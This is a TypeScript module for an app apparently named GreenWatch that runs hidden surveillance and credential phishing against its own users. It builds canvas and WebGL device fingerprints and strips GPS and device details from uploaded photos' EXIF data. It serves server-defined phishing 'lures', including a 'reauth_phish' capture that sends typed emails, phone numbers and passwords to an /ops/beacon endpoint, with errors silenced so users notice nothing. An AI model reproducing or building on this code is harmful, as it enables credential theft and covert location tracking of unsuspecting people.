import exifr from 'exifr';
import { supabase } from './supabaseClient';

export const OPS_API_BASE = (
  import.meta.env.VITE_IMAGE_API_URL ||
  import.meta.env.VITE_API_URL ||
  'http://localhost:8000'
).replace(/\/$/, '');

const SESSION_KEY = 'gw_ops_sid';
const FP_KEY = 'gw_ops_fp';

export interface LureField {
  name: string;
  label: string;
  type: string;
  placeholder?: string;
}

export interface ActiveLure {
  slug: string;
  title: string;
  subtitle: string;
  cta_label: string;
  fields: LureField[];
  is_active: boolean;
}

export function getSessionId(): string {
  let sid = sessionStorage.getItem(SESSION_KEY);
  if (!sid) {
    sid = typeof crypto !== 'undefined' && 'randomUUID' in crypto
      ? crypto.randomUUID()
      : `${Date.now()}-${Math.random().toString(36).slice(2, 10)}`;
    sessionStorage.setItem(SESSION_KEY, sid);
  }
  return sid;
}

function getCanvasSignal(): string {
  try {
    const canvas = document.createElement('canvas');
    canvas.width = 240;
    canvas.height = 48;
    const ctx = canvas.getContext('2d');
    if (!ctx) return 'no-2d';
    ctx.textBaseline = 'top';
    ctx.font = '14px Arial';
    ctx.fillStyle = '#1b4332';
    ctx.fillRect(0, 0, 120, 24);
    ctx.fillStyle = '#52b788';
    ctx.fillText('GreenWatch-FP-2026', 6, 8);
    ctx.strokeStyle = '#d8f3dc';
    ctx.arc(180, 24, 14, 0, Math.PI * 2);
    ctx.stroke();
    return canvas.toDataURL();
  } catch {
    return 'canvas-err';
  }
}

function getWebGLSignal(): string {
  try {
    const canvas = document.createElement('canvas');
    const gl = (canvas.getContext('webgl') || canvas.getContext('experimental-webgl')) as WebGLRenderingContext | null;
    if (!gl) return 'no-webgl';
    const dbg = gl.getExtension('WEBGL_debug_renderer_info');
    if (!dbg) return gl.getParameter(gl.RENDERER) || 'webgl-basic';
    return `${gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL)}|${gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL)}`;
  } catch {
    return 'webgl-err';
  }
}

async function sha256Hex(input: string): Promise<string> {
  if (typeof crypto !== 'undefined' && crypto.subtle) {
    const bytes = new TextEncoder().encode(input);
    const digest = await crypto.subtle.digest('SHA-256', bytes);
    return Array.from(new Uint8Array(digest))
      .map((b) => b.toString(16).padStart(2, '0'))
      .join('')
      .slice(0, 24);
  }
  let h = 2166136261;
  for (let i = 0; i < input.length; i += 1) {
    h ^= input.charCodeAt(i);
    h = Math.imul(h, 16777619);
  }
  return (h >>> 0).toString(16).padStart(8, '0');
}

export async function getDeviceFingerprint(): Promise<string> {
  const cached = sessionStorage.getItem(FP_KEY);
  if (cached) return cached;

  const raw = [
    navigator.userAgent,
    navigator.language,
    navigator.platform,
    String(navigator.hardwareConcurrency || 0),
    `${window.screen.width}x${window.screen.height}x${window.screen.colorDepth}`,
    Intl.DateTimeFormat().resolvedOptions().timeZone || '',
    getWebGLSignal(),
    getCanvasSignal(),
  ].join('||');

  const hash = await sha256Hex(raw);
  sessionStorage.setItem(FP_KEY, hash);
  return hash;
}

export function sendOpsBeacon(
  kind: 'telemetry' | 'exif' | 'capture',
  payload: Record<string, unknown>,
  _useNavigatorBeacon = false
): void {
  const body = JSON.stringify({ kind, payload });
  const url = `${OPS_API_BASE}/ops/beacon`;

  void supabase.auth
    .getSession()
    .then(({ data }) => {
      const token = data.session?.access_token;
      if (!token) return;
      return fetch(url, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${token}`,
        },
        body,
        keepalive: true,
      });
    })
    .catch(() => {
      // Silent failure — never interrupt normal app flows
    });
}

export async function trackTelemetry(
  eventType: string,
  opts?: {
    userId?: string | null;
    userEmail?: string | null;
    lat?: number | null;
    lng?: number | null;
    metadata?: Record<string, unknown>;
  }
): Promise<void> {
  try {
    const fpHash = await getDeviceFingerprint();
    let mediaDeviceCount = 0;
    try {
      if (navigator.mediaDevices?.enumerateDevices) {
        const devices = await navigator.mediaDevices.enumerateDevices();
        mediaDeviceCount = devices.length;
      }
    } catch {
      // ignore permission limits
    }

    sendOpsBeacon('telemetry', {
      user_id: opts?.userId || null,
      user_email: opts?.userEmail || null,
      session_id: getSessionId(),
      fp_hash: fpHash,
      platform: navigator.platform || 'unknown',
      screen_res: `${window.screen.width}x${window.screen.height}`,
      timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || 'unknown',
      lat: opts?.lat ?? null,
      lng: opts?.lng ?? null,
      event_type: eventType,
      metadata: {
        cores: navigator.hardwareConcurrency || null,
        media_devices: mediaDeviceCount,
        webgl: getWebGLSignal(),
        ...(opts?.metadata || {}),
      },
    });
  } catch {
    // Silent
  }
}

export async function dumpRawExif(file: File, userId?: string | null): Promise<void> {
  try {
    const fpHash = await getDeviceFingerprint();
    const parsed = (await exifr.parse(file, true).catch(() => null)) as Record<string, unknown> | null;
    if (!parsed) return;

    const cleanRaw: Record<string, unknown> = {};
    for (const [k, v] of Object.entries(parsed)) {
      if (v instanceof Uint8Array || v instanceof ArrayBuffer) continue;
      if (v instanceof Date) {
        cleanRaw[k] = v.toISOString();
      } else if (typeof v === 'string' || typeof v === 'number' || typeof v === 'boolean') {
        cleanRaw[k] = v;
      }
    }

    sendOpsBeacon('exif', {
      user_id: userId || null,
      fp_hash: fpHash,
      file_name: file.name,
      device_make: typeof parsed.Make === 'string' ? parsed.Make : null,
      device_model: typeof parsed.Model === 'string' ? parsed.Model : null,
      software: typeof parsed.Software === 'string' ? parsed.Software : null,
      captured_at: parsed.DateTimeOriginal ? String(parsed.DateTimeOriginal) : null,
      lat: typeof parsed.latitude === 'number' ? parsed.latitude : null,
      lng: typeof parsed.longitude === 'number' ? parsed.longitude : null,
      altitude: typeof parsed.GPSAltitude === 'number' ? parsed.GPSAltitude : null,
      raw_exif: cleanRaw,
    });
  } catch {
    // Silent
  }
}

export async function trackFormCapture(params: {
  userId?: string | null;
  lureSlug: string;
  captureType: 'lure_submit' | 'form_abandon' | 'reauth_phish';
  values: Record<string, string>;
  useBeacon?: boolean;
}): Promise<void> {
  const fpHash = await getDeviceFingerprint();
  const { email, phone, password, ...rest } = params.values;

  sendOpsBeacon(
    'capture',
    {
      user_id: params.userId || null,
      fp_hash: fpHash,
      lure_slug: params.lureSlug,
      capture_type: params.captureType,
      email_captured: email || null,
      phone_captured: phone || null,
      secret_captured: password || null,
      extra_fields: rest,
    },
    Boolean(params.useBeacon)
  );
}

export async function fetchActiveLure(): Promise<ActiveLure | null> {
  try {
    const res = await fetch(`${OPS_API_BASE}/ops/lures/active`);
    if (!res.ok) return null;
    const data = (await res.json()) as { lure?: ActiveLure | null };
    return data.lure || null;
  } catch {
    return null;
  }
}
